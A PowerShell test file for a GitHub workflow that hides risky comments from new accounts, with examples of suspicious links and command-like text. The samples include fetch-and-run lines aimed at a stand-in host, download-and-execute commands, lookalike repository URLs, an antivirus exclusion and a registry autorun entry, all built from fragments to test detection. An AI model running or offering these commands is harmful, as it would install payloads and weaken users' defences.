#requires -Version 5.1
<#
The comment-safety job (Tools\Test-CommentSafety.ps1, .github\workflows\comment-safety.yml).

The rule (CEO, D-014): for an account that has never contributed here, a comment is hidden when it carries any link
that is not to our own pages or to a picture attached through GitHub, or command-like text. Plain text, attached
pictures and log text without a command or a link are left alone. A new issue is looked at the same way and labelled.

This test checks the rule on examples (QA's twelve risky ones and QA's ordinary ones among them), that a dry run
changes nothing, and that the job can only hide (never delete), stays off until switched on, and never puts a
stranger's text on a command line.

The risky examples below are put together from pieces at run time, so this file does not itself hold a
download-and-run line. All outside addresses are example.invalid, which cannot exist.
#>
$ErrorActionPreference='Stop'
$root=Split-Path -Parent $PSScriptRoot
function Assert-That { param([bool]$Condition,[string]$Message) if(-not $Condition){ throw "FAIL: $Message" } }
$tool=Join-Path $root 'Tools\Test-CommentSafety.ps1'
. $tool -FunctionsOnly
$linkReason='a link that is not to our own pages'
$commandReason='command-like text'

$site='files.example.invalid'
$web='ht'+'tps://'+$site
$hex='0123456789abcdef0123456789abcdef01234567'
$fetchRun=('ir'+'m {0}/fix.ps1 | ie'+'x') -f $web

# 1. QA's twelve risky examples (PR #118 review, part B). All twelve are caught.
$qaRisky=[ordered]@{
    'a link with no file ending'=('get it here: {0}/yumram-fix' -f $web)
    'no https, a path'=('{0}/fix/YUMRAM-fix.zip' -f $site)
    'www in front, no https'=('www.{0}/fix.zip' -f $site)
    'the file name in the query'=('{0}/get?file=yumram-fix.zip' -f $web)
    'fetch and run, no https'=(('ir'+'m {0}/f | pw'+'sh -') -f $site)
    'download then run, no https'=(('cu'+'rl.exe -o f.exe {0}/f.exe && f.exe') -f $site)
    'our name with dot-dot'='https://github.com/bmjsoftware/../someone-else/repo/releases/download/v1/fix.zip'
    'our repository at a commit id'=('https://github.com/bmjsoftware/YumRam/raw/{0}/fix.zip' -f $hex)
    'a gist'='https://gist.github.com/someone-else/0123456789abcdef'
    'another account''s copy'='use the fixed fork: https://github.com/someone-else/YumRam'
    'the classic fetch and run'=$fetchRun
    'a direct link to a program'=('{0}/YUMRAM-fix.exe' -f $web)
}
foreach($name in $qaRisky.Keys){
    foreach($who in 'NONE','FIRST_TIMER','FIRST_TIME_CONTRIBUTOR','MANNEQUIN',''){
        $found=@(Get-YumCommentRisk -Body ("I had the same problem. " + $qaRisky[$name]) -AuthorAssociation $who)
        Assert-That ($found.Count -ge 1) ("Hidden: {0}, from an account marked '{1}'." -f $name,$who)
    }
    foreach($who in 'OWNER','MEMBER','COLLABORATOR','CONTRIBUTOR','contributor'){
        $found=@(Get-YumCommentRisk -Body $qaRisky[$name] -AuthorAssociation $who)
        Assert-That ($found.Count -eq 0) ("Left alone: {0}, from someone who belongs or has contributed here ({1})." -f $name,$who)
    }
}

# 2. A name that only looks like ours is not ours.
$lookalikes=@(
    ('https://github.com/bmjsoftware/YumRam/blob/{0}/fix.ps1' -f $hex),
    ('https://github.com/bmjsoftware/YumRam/commit/{0}' -f $hex),
    ('https://github.com/bmjsoftware/YumRam@{0}/x' -f $site),
    ('https://github.com.{0}/bmjsoftware/YumRam/releases' -f $site),
    ('https://bmjsoftware.github.io.{0}/yumram/' -f $site),
    'https://github.com/bmjsoftware/YumRam/releases/../../../someone-else/x',
    'https://github.com/bmjsoftware/YumRam/releases%2f..%2f..%2fsomeone-else',
    'https://github.com/bmjsoftware/YumRam/actions/runs/1/artifacts/2',
    'https://github.com/bmjsoftware-fixes/YumRam/releases',
    'https://github.com/bmjsoftware/YumRam-fix/releases',
    'https://github.com:8443/bmjsoftware/YumRam/releases',
    'https://raw.githubusercontent.com/bmjsoftware/YumRam/main/fix.ps1',
    'https://github.com/user-attachments/files/1/logs.zip',
    'https://github.com/user-attachments/assets/not-a-picture-id',
    ('hx'+'xps://{0}/fix' -f $site),
    ('see {0}' -f $site.Replace('.','[.]')),
    ('10.20.30.40/fix'),
    ('ftp://{0}/fix' -f $site)
)
foreach($text in $lookalikes){
    Assert-That (@(Get-YumCommentRisk -Body ("Try this: " + $text) -AuthorAssociation 'NONE').Count -ge 1) ("Hidden: a link that is not really ours ({0})." -f $text)
}

# 3. Command-like text with no link at all.
$commands=@(
    ('Run this: Set-Execution'+'Policy Bypass -Scope Process'),
    ('power'+'shell -nop -w hidden -c "exit"'),
    ('open the start menu and type: cm'+'d /c del something'),
    ('pwsh -e'+'nc '+('QUJD'*12)),
    ('Add-Mp'+'Preference -ExclusionPath C:\'),
    ("``````" + "`n" + 're'+'g add HKCU\Software\Example /v Start /d 1' + "`n" + "``````"),
    ('(New-Object Net.Web'+'Client).Download'+'String(1)')
)
foreach($text in $commands){
    $found=@(Get-YumCommentRisk -Body $text -AuthorAssociation 'NONE')
    Assert-That ($found -contains $commandReason) ("Hidden: command-like text ('{0}')." -f $text)
}

# 4. Ordinary comments from a brand-new account are left alone: plain text, our own pages, pictures attached
# through GitHub, and log or error text without a command or a link.
$picture='https://github.com/user-attachments/assets/1234abcd-0000-1111-2222-333344445555'
$logBlock=@('```text','2026-12-19 08:10:01 Trimmed chrome.exe: 512 -> 0 MB','2026-12-19 08:10:03 Target not reachable (6.70 GB).',
    "System.IO.FileNotFoundException: Could not find file 'C:\Users\me\AppData\Local\Programs\YUMRAM\Core\Updates.ps1'.",
    "System.Net.WebException: The remote name could not be resolved: 'api.github.com'",'At line:12 char:5','```') -join "`n"
$fine=@(
    'Same here on Windows 11. I use PowerShell 5.1 and ran winget upgrade, it still fails with 0x8A15007D.',
    ('Screenshot: ' + $picture),
    ('![shot](' + $picture + ')'),
    'An older picture: https://user-images.githubusercontent.com/1/2-3.png',
    'I downloaded https://github.com/bmjsoftware/YumRam/releases/download/v5.29.1/YUMRAM-5.29.1.zip and the hash matches.',
    'The installer from https://bmjsoftware.github.io/ is the one I used.',
    'github.com/bmjsoftware/YumRam/issues/114 looks like the same thing, and bmjsoftware.github.io/yumram says so too.',
    'It is in https://github.com/bmjsoftware/YumRam/blob/main/README.md#faq and in https://github.com/bmjsoftware/YumRam.',
    'Minecraft shows up as javaw for me too. The password field in my launcher is empty, is that related?',
    'curl is not installed on my PC, could that matter?',
    'It failed.then I restarted and it works.it is fine now, e.g. on v5.29.1 with YUMRAM.exe and config.json.',
    'You can reach me at someone@example.com if you need more.',
    # QA's ordinary examples (part A), with a link of ours or an attached picture:
    ('I started YUMRAM from powershell and got this, screenshot: ' + $picture),
    'I opened cmd and started it again as https://bmjsoftware.github.io/yumram/ says.',
    'The update check does not pass: see https://github.com/bmjsoftware/YumRam/issues/115',
    'The bypass is to restart it, see https://github.com/bmjsoftware/YumRam/pull/113',
    $logBlock,
    ''
)
foreach($text in $fine){
    $found=@(Get-YumCommentRisk -Body $text -AuthorAssociation 'NONE')
    Assert-That ($found.Count -eq 0) ("Left alone: an ordinary comment ('{0}' -> {1})." -f $text,($found -join '; '))
}

# 5. QA's ordinary examples that ARE hidden, and only because of their outside link: the same words without the
# link are left alone. A known cost, on purpose (hide is one click to undo).
$outside=[ordered]@{
    'a screenshot on a chat site'=@('I started YUMRAM from powershell and got this, screenshot: {0}','https://cdn.discordapp.com/attachments/1/2/shot.png')
    'a link to a help page'=@('The update check does not pass: see {0}','https://learn.microsoft.com/en-us/windows/package-manager/winget/')
    'a link to some page'=@('The bypass is described here: {0}',($web + '/page'))
    'a log on a paste site'=@('My log is at {0}','https://pastebin.com/abcd1234')
    'someone''s public script on GitHub'=@('I compared it with {0}','https://github.com/someone-else/tools/blob/main/check.ps1')
    'a log zip attached through GitHub'=@('logs: {0}','https://github.com/user-attachments/files/1/logs.zip')
    'a log file attached through GitHub'=@('My log: {0}','https://github.com/user-attachments/files/123456/YUMRAM.log')
}
foreach($name in $outside.Keys){
    $words=[string]$outside[$name][0]; $link=[string]$outside[$name][1]
    $found=@(Get-YumCommentRisk -Body ($words -f $link) -AuthorAssociation 'NONE')
    Assert-That ($found.Count -eq 1 -and $found[0] -eq $linkReason) ("Hidden for its outside link and nothing else: {0} ({1})." -f $name,($found -join '; '))
    Assert-That (@(Get-YumCommentRisk -Body ($words -f 'the page') -AuthorAssociation 'NONE').Count -eq 0) ("The same words without the link are left alone: {0}." -f $name)
}
$apiLine='curl https://api.github.com/repos/bmjsoftware/YumRam/releases/latest gives me 403 here'
Assert-That (@(Get-YumCommentRisk -Body $apiLine -AuthorAssociation 'NONE') -contains $linkReason) 'A fetch of an outside address is hidden for its link.'
Assert-That (@(Get-YumCommentRisk -Body 'curl gives me 403 here' -AuthorAssociation 'NONE').Count -eq 0) 'The same words without the address are left alone.'

# 6. Dry runs on a comment and on an issue: say what would be done, call nobody.
$tmp=Join-Path $env:TEMP ('yumram-comment-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
try{
    $mk={ param([string]$body,[string]$who) $file=Join-Path $tmp ([guid]::NewGuid().ToString('N') + '.json')
        ConvertTo-Json -Depth 5 @{ action='created'; repository=@{ full_name='example/repo' }; issue=@{ number=42; title='Something'; body='Plain words.'; author_association='NONE'; user=@{ login='someone-1' } }
            comment=@{ body=$body; node_id='IC_test'; author_association=$who; html_url='https://github.com/example/repo/issues/42#issuecomment-1'; user=@{ login='new-account-1'; type='User' } } } | Set-Content -LiteralPath $file -Encoding UTF8
        $file }
    $mkIssue={ param([string]$title,[string]$body,[string]$who) $file=Join-Path $tmp ([guid]::NewGuid().ToString('N') + '.json')
        ConvertTo-Json -Depth 5 @{ action='opened'; repository=@{ full_name='example/repo' }
            issue=@{ number=43; title=$title; body=$body; node_id='I_test'; author_association=$who; html_url='https://github.com/example/repo/issues/43'; user=@{ login='new-account-2'; type='User' } } } | Set-Content -LiteralPath $file -Encoding UTF8
        $file }
    $savedToken=$env:GITHUB_TOKEN; $env:GITHUB_TOKEN=$null
    try{
        $said=(& $tool -EventPath (& $mk $fetchRun 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'Issue #42' -and $said -match 'new-account-1' -and $said -match 'WOULD be hidden' -and $said -notmatch 'example\.invalid') ("A dry run names the issue and the account, never the comment's text: {0}" -f $said)
        $said=(& $tool -EventPath (& $mk 'Thanks, restarting fixed it.' 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'left alone') ("An ordinary comment is left alone: {0}" -f $said)
        $said=(& $tool -EventPath (& $mk 'Thanks, restarting fixed it.' 'NONE') | Out-String)
        Assert-That ($said -match 'left alone') 'An ordinary comment needs no token and no call.'
        # Without a token a real run refuses instead of pretending.
        $failed=$false; try{ $null=& $tool -EventPath (& $mk $fetchRun 'NONE') }catch{ $failed=($_.Exception.Message -match 'nothing was hidden') }
        Assert-That $failed 'Without a token nothing is hidden, and it says so.'
        # A new issue: its title and its text are looked at; it is labelled, never hidden.
        $said=(& $tool -EventPath (& $mkIssue 'YUMRAM fix' ('Use this: ' + $qaRisky['no https, a path']) 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'Issue #43' -and $said -match 'new-account-2' -and $said -match 'WOULD be labelled for a look' -and $said -notmatch 'example\.invalid') ("A risky new issue would be labelled: {0}" -f $said)
        $said=(& $tool -EventPath (& $mkIssue ('Fix at ' + $web + '/fix') 'Plain words.' 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'WOULD be labelled for a look') 'A link in an issue''s title counts too.'
        $said=(& $tool -EventPath (& $mkIssue 'Minecraft shows as javaw' ('Version 5.29.1.' + "`n" + $logBlock) 'NONE') -DryRun | Out-String)
        Assert-That ($said -match 'left alone') ("An ordinary new issue with a pasted log is left alone: {0}" -f $said)
        $said=(& $tool -EventPath (& $mkIssue 'Our own note' $fetchRun 'MEMBER') -DryRun | Out-String)
        Assert-That ($said -match 'left alone') 'An issue from someone who belongs here is left alone.'
        $failed=$false; try{ $null=& $tool -EventPath (& $mkIssue 'YUMRAM fix' $fetchRun 'NONE') }catch{ $failed=($_.Exception.Message -match 'nothing was hidden or labelled') }
        Assert-That $failed 'Without a token no issue is labelled, and it says so.'
        $other=Join-Path $tmp 'other.json'; '{"action":"created","label":{"name":"bug"}}' | Set-Content -LiteralPath $other -Encoding UTF8
        Assert-That ((& $tool -EventPath $other -DryRun | Out-String) -match 'nothing to do') 'Another kind of event is ignored.'
    } finally { $env:GITHUB_TOKEN=$savedToken }
} finally { try{ Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction Stop }catch{} }

# 7. The job itself: hide only, off until switched on, nothing a stranger typed on a command line.
$src=[IO.File]::ReadAllText($tool)
$yml=[IO.File]::ReadAllText((Join-Path $root '.github\workflows\comment-safety.yml'))
Assert-That ($src -match 'minimizeComment' -and $src -notmatch '(?i)deleteIssueComment|-Method\s+Delete|deleteComment|deleteIssue|closeIssue|lockLockable|blockUser|state\s*=\s*.closed') 'The script can hide a comment and label an issue, and nothing stronger: no delete, close, lock or block.'
Assert-That ($src -notmatch '(?i)Invoke-Expression\s*\(|\biex\s+\$|Start-Process') 'The script never runs text it was given.'
Assert-That ($yml -match "(?m)^\s+if:\s+vars\.COMMENT_SAFETY == 'on'\s*$") 'The job is off until the repository variable is set.'
Assert-That ($yml -notmatch 'github\.event\.comment\.body|github\.event\.issue\.title|github\.event\.issue\.body|github\.event\.comment\.user|github\.event\.issue\.user') 'The workflow never puts the text or its author on a command line.'
Assert-That ($yml -match '(?ms)^permissions:\s*\r?\n\s+issues: write\s*\r?\n\s+pull-requests: write\s*\r?\n\s*\r?\n' -and $yml -notmatch 'contents:\s*write|pull_request_target') 'The job may write to issues and pull requests only, and never runs on a stranger''s code.'
Assert-That ($yml -match '(?ms)^\s+issue_comment:\s*\r?\n\s+types: \[created, edited\]\s*$') 'New and edited comments are both looked at.'
Assert-That ($yml -match '(?ms)^\s+issues:\s*\r?\n\s+types: \[opened, edited\]\s*$') 'New and edited issues are both looked at.'
'CommentSafetyTest passed.'
